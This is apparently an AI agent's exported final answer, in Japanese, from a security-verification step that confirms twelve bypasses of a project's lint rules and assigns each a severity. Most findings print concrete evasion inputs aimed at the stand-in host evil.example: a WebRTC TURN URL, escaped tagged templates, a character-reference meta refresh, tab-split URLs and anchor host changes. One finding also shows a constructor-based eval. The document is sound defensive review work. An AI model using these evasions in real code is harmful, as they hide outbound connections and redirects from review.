# verify:SEC（ワークフローのエージェントの最終回答）

- 記録: wf_dce9ba70-66b / agent-ad3fc6305ced8bb8f
- フェーズ: Verify
- 最終回答の時刻（記録の timestamp、UTC）: 2026-12-05T09:13:08.903Z
- 書き出し: tools/workflows/export_agent_results.mjs（記録から機械的に取り出したもの。内容は手を加えていない）

## 構造化された回答（StructuredOutput）

```json
{
  "verdicts": [
    {
      "id": "SEC-01",
      "refuted": false,
      "specIssue": false,
      "severity": "high",
      "reason": "再現した（SEC_verify/repo のコピー）。HEAD と今の比べ: 入力 `x = {} / 1, new RTCPeerConnection({…'turn:evil.example:3478'…}), 2 / 1;` と fetch( の形は、HEAD の道具ではソースも dist も拾う。今の道具ではどちらも何も出ない。jsRuntimeView（check_lex.mjs:349）が、正規表現と読み違えた範囲を空白にするため。今回の 12 件の中で、T1a-3 で悪くなった（後退した）のはこの 1 件だけ。\n型の検査も通る形を確かめた。`export const probeY = [+{ a: Date.now() } / 1, new RTCPeerConnection({ iceServers: [{ urls: 'turn:evil.example:3478' }] }), 2 / 1];` を boot.js（コピー）に足して npm run lint を流すと、終了コードは 0（tsc の 3 つの設定も含む。@ts-expect-error は要らない）。dist/index.html に `new RTCPeerConnection({iceServers:[{urls:\"turn:evil.example:3478\"}]})` が残る。HEAD の道具ではこの形もソースと dist の両方で落ちる。\n`{}` は esbuild が NaN に畳むので、dist では拾われる。`{ a: Date.now() }` のような畳めない中身なら、dist も抜ける。識別子 of の形はソースだけを抜け、dist は拾う（minify が名前を変えるため）。\nほかの網も止めない: CSP は WebRTC を止めない（guidelines §4.1 の注）。N3 ⑥ の WebRTC の差し替えは T1c-1 から。dist の検査は最後の網だが、T1a-3 の前は生の文字に当てていて字句の読み違いに左右されなかった。今は字句の読み違いで消える。以上から重大度は high のまま。\n開発者が直せる: API と入口の行を、正規表現の中身を残した形に当てる（HEAD と同じ範囲）。仕様の「正規表現のリテラルは見ない（N2 ③ の既知の見逃し）」が URL の行だけを指すことは、テックリードに確かめてもらう。"
    },
    {
      "id": "SEC-02",
      "refuted": false,
      "specIssue": true,
      "severity": "medium",
      "reason": "再現した。`firstOf`https\\x3a//evil.example`` と id`\\x5c\\x5cevil.example`、`setAttribute(id`http\\x2dequiv`, 'refresh')` は、今の道具でも HEAD でも、ソースと dist の両方を抜ける（T1a-3 の前からある穴で、後退ではない）。\nboot.js（コピー）に足して npm run lint を流すと、終了コードは 0。dist に `l`https\\x3a//evil.example`` が残る。esbuild はタグ付きのテンプレートの書いた文字を残すので、文字列の連結（既知の見逃し）と違い、dist の網も抜ける。連結は esbuild が畳むので、dist で拾う（確かめた）。\n実行すると 'https://evil.example' になる（Node で確かめた）。タグの関数の第 1 引数は実行時の文字で、書いたとおりになるのは .raw だけ。そのため仕様（T1_spec §1.1 ② の AC-05、guidelines N2 ③）の「ほかのタグは確かめられないので安全の側に倒す＝書いたとおりに数える」は、安全の側になっていない。開発者が仕様どおりに作っても直らないので、仕様の直しになる（書いたとおりの形と実行時の形の両方に当てる）。\nほかの網: CSP は画面の遷移を止めない。わざと書いた形が要るので medium。"
    },
    {
      "id": "SEC-03",
      "refuted": false,
      "specIssue": true,
      "severity": "medium",
      "reason": "再現した。src/index.html（コピー）の body に `<meta http-equiv=\"&#114;efresh\" content=\"0;url=&#104;ttps&#58;&#47;&#47;evil.example\">` と、同じ形の `<a href>` を足した。npm run lint の終了コードは 0（ソースの LINT-01・LINT-09、dist の LINT-01・02 は合格）で、dist/index.html の 22・23 行にそのまま残る。HEAD でも同じ（前からある穴）。\n実ブラウザでも確かめた。Playwright の Chromium の setContent で、meta の httpEquiv は 'refresh'、content は '1;url=https://evil.example' に戻った。https://evil.example/ への要求が起きることも、route の記録で見た。\nCSP は画面の遷移を止めず、LINT-02 は CSP のメタしか見ない。ソースと dist のどちらの網も止めない。\n仕様（AC-05「HTML と CSS の本文は書いたとおりの文字で数える」、AC-T1a-15 の dist の側）のとおりに作っても直らないので、specIssue（文字参照を戻した形にも当てる仕様の直し）。小さなテンプレートをわざと書き換える形が要るので medium。"
    },
    {
      "id": "SEC-04",
      "refuted": false,
      "specIssue": false,
      "severity": "low",
      "reason": "再現した。ソースでは `[...`https\\x3a//evil.example`]` と `f(...`https\\x3a//…`)`、\\x5c\\x5c の形が、今も HEAD も通る。isTagPosition が \"...\" の最後の \".\" をプロパティとみなし、タグ付きとして書いたとおりに数えるため。\ndist では拾う。esbuild は、タグの無いテンプレートの文字を実行時の文字で出し直す（`${}` の入った形でも `https://evil.example/${e}` になる）ので、dist の LINT-01 が当たる。抜けるのはソースの層だけなので low。\nAC-05 は、タグの無いテンプレートを実行時の文字に戻すと決めている。字句の誤りで、開発者が直せる（check_lex.mjs）。"
    },
    {
      "id": "SEC-05",
      "refuted": false,
      "specIssue": false,
      "severity": "medium",
      "reason": "再現した。lexComment は、行のコメントを \\n でしか閉じない。U+2028 は JS の行の終わりなので、その後ろは実際に動くコードになる。Node で実行すると後ろが動き（hit=1）、esbuild もその文を出力した（`el.innerHTML=s`）。\nend-to-end でも確かめた。src/core/zls.js（コピー）に `// c<U+2028>return Math.random();` を、boot.js に `// c<U+2028>el.innerHTML = s;` を足して npm run lint を流すと、終了コードは 0（LINT-08・09・10 は合格で、tsc も通る）。\nHEAD も同じで、前からある穴。LINT-08・09・10 には dist の網が無いので、どこでも止まらない。LINT-01 だけは、dist の検査が esbuild の出力で拾う。\nLINT-08 は文字列の連結でも抜けない規則（Math[ と globalThis を禁止しているため）だが、この形では 1 文字の見えない文字で丸ごと抜ける。字句の誤りで、開発者が直せる。"
    },
    {
      "id": "SEC-06",
      "refuted": false,
      "specIssue": true,
      "severity": "low",
      "reason": "再現した。el['set\\x48TMLUnsafe'](s)・el['inner\\x48TML'] = s・D['parse\\x48TMLUnsafe'](s)・el['setHTMLUnsafe'](s) は、ソースの LINT-09 を抜ける。HEAD でも innerHTML の形は同じで、前からある穴。dist には LINT-09 の網が無い。エスケープの無い el['setHTMLUnsafe'] は落ちるので、AC-T1a-15 は満たしている。\nただし LINT-09 は、文字列の連結 `el['inner' + 'HTML'] = s` でも、ソースで抜け、dist でも止まらない（確かめた）。エスケープで書いたキーは、新しい種類の抜け道ではない。CSP（script-src のハッシュ）が、注入した HTML の script とイベント属性を止めるので、害も小さい。そのため low。\n実行時の文字で数えるのは、仕様（AC-05）では LINT-01 だけ。LINT-09・10 に広げるか、D1 に既知の見逃し（連結とエスケープ）として書くかは、テックリードが決めること（specIssue）。"
    },
    {
      "id": "SEC-07",
      "refuted": false,
      "specIssue": true,
      "severity": "low",
      "reason": "LINT-08 だけを当てると通ることは再現した。ただし、指摘の主な入力は npm run lint で止まる。npm run lint の中の `tsc -p tsconfig.core.json`（lib は ES2022、types は []。guidelines の表で「DOM の型が混ざると型エラー」としている）が、top・frames・parent を TS2304・TS2552（Cannot find name）で落とす（src/core のコピーで確かめた）。レビュアーの入力は lintFile だけに通したもので、tsc を含めていない。\nnpm run lint を終了コード 0 で抜けるのは、緩い（strict でない）モードの this の形だけ: `/** @this {any} */ function g() { return this; }` と `g().Math.random()`。dist/index.html の \"use strict\" は 0 件だった。esbuild の IIFE を vm の緩いモードで動かすと、g() はグローバルを返し、Math.random は数を返した。Node の ESM（strict）では undefined になる。手の込んだ形なので low。HEAD でも同じ。\nthis・プロパティの .Math を禁止するか、dist に strict を付けるか（build.mjs は範囲の外）は、仕様の判断なので specIssue。"
    },
    {
      "id": "SEC-08",
      "refuted": false,
      "specIssue": true,
      "severity": "low",
      "reason": "再現した。src/core で `const { normalize } = String.prototype;` と `const { normalize: n } = '';` は LINT-08 を抜ける。npm run lint（tsc を含む）も終了コード 0 で通る。文字列のキーの s['normalize']・n['toLocaleString']()・s['localeCompare']('a') も通る。HEAD でも同じ。\n仕様（T1_spec §1.1 ② の BREAK-09、AC-T1a-15 の入力）が書いているのは、点の付いた形（.normalize・s.normalize?.(…)・const n = s.normalize）だけ。分割代入と文字列のキーの添字は、一覧の外にある（後者は開発者の質問 ① で未決）。仕様どおりに作っても残るので、specIssue（Math と同じく分割代入を明記するか、既知の見逃しにするかはテックリードが決める）。\nなお `\\bnormalize(?![\\w$])` にしても、今の src で誤検知は出ない（normalizeName は当たらない）。文字列の連結でも同じように抜けるので、わざと書く形。normalize は同じエンジンの中では決まった結果になる（危ないのはエンジンの Unicode の版の違い）。そのため low。"
    },
    {
      "id": "SEC-09",
      "refuted": false,
      "specIssue": true,
      "severity": "medium",
      "reason": "再現した。`'/\\t/evil.example'`・生のタブ・`'/\\n/evil.example'` は、今も HEAD もソースと dist の両方を抜ける（前からある穴）。HTML の `href=\"/&#9;/evil.example\"` も、ソースの LINT-01 を抜ける。\nNode の WHATWG URL で `new URL('/\\t/evil.example', 'https://app.example/')` を解くと 'https://evil.example/' になり、'/\\n/' も同じ。実ブラウザの Playwright の確認は about:blank の上だったので、この件の証拠にはしない。\n抜けるのは \"/\" と \"/\" の間を割った形だけ。`'ht\\ttps://evil.example'` と `'https:/\\t/…'` は今も拾う。\nAC-05 で \\t が本物のタブに戻るようになったので、「実行時の文字で数える」の続きにあたる。URL の解析が TAB・LF・CR を除くことは仕様（N2 ③）の URL の形に無く、specIssue。\nほかの網: 外へ移るには a.href と click() のような受け口が要る。location・open( は別の行で拾う。CSP は画面の遷移を止めない。dist の網も抜けるので medium。"
    },
    {
      "id": "SEC-10",
      "refuted": false,
      "specIssue": true,
      "severity": "low",
      "reason": "再現した。`const a = doc.createElement('a'); a.href = ''; a.host = 'evil.example'; a.click();` は、ソースと dist の LINT-01 を抜ける。dist には `e.host=\"evil.example\",e.click()` が残る。HEAD でも同じで、T1a-3 で変えた所の外。\nN2 ② が部品への代入として禁止しているのは location だけで、仕様の一覧の外にある（specIssue。禁止するか、既知の見逃しにして N3 の route に任せると書くか）。CSP は画面の遷移を止めない。ただし、わざと書く形で、要る手順も多いので low のまま。"
    },
    {
      "id": "SEC-11",
      "refuted": false,
      "specIssue": true,
      "severity": "low",
      "reason": "LINT-08 だけを当てると通ることは再現した。ただし、指摘の入力の多くは npm run lint で止まる。tsc -p tsconfig.core.json（lib は ES2022、types は []）が、crypto.getRandomValues・crypto.randomUUID・setTimeout を TS2304 で、process.hrtime を TS2591 で落とす（コピーで確かめた）。\nnpm run lint を終了コード 0 で抜けたのは、次の 2 つだけ。① new WeakRef(o).deref()（ES2021 の lib にあり、GC の具合で結果が変わる）。② ({}).constructor.constructor('…')()（LINT-10 も抜ける）。② は、ブラウザでは CSP（'unsafe-eval' が無い）が EvalError で止める。Node のユニットテストでだけ動く。HEAD でも同じ。\n禁止するものを並べる方式の穴で、許すものを並べる方式に変えるか、既知の見逃しとして §5.2 に書くかは仕様の判断（specIssue）。残るのは WeakRef だけなので low。"
    },
    {
      "id": "SEC-12",
      "refuted": false,
      "specIssue": true,
      "severity": "low",
      "reason": "再現した。test/unit/x.test.js として `import { createRequire } from 'node:module'; createRequire(import.meta.url)(u)` を書くと、LINT-07 を抜ける。Node v22.23.4 では、require(esm) で src のモジュールを実際に読めた。HEAD にはこの規則そのものが無い。\ntest/Unit/… のパスには、test/unit の規則が掛からない（入口の一覧からも外れる）。\n対照として、test/unit の `await import(u)` は今どおり落ちる。仕様（SPEC-08、guidelines §5.2）が誤りにしているのは、非リテラルの動的 import( だけで、node: の組み込みは許している。createRequire を誤りにするかどうかは仕様の判断（specIssue）。テストのコードの依存の向きの問題で、配る物には入らないので low。"
    }
  ]
}
```

## 最後のテキスト

Now SEC-03 (HTML character references in src/index.html).
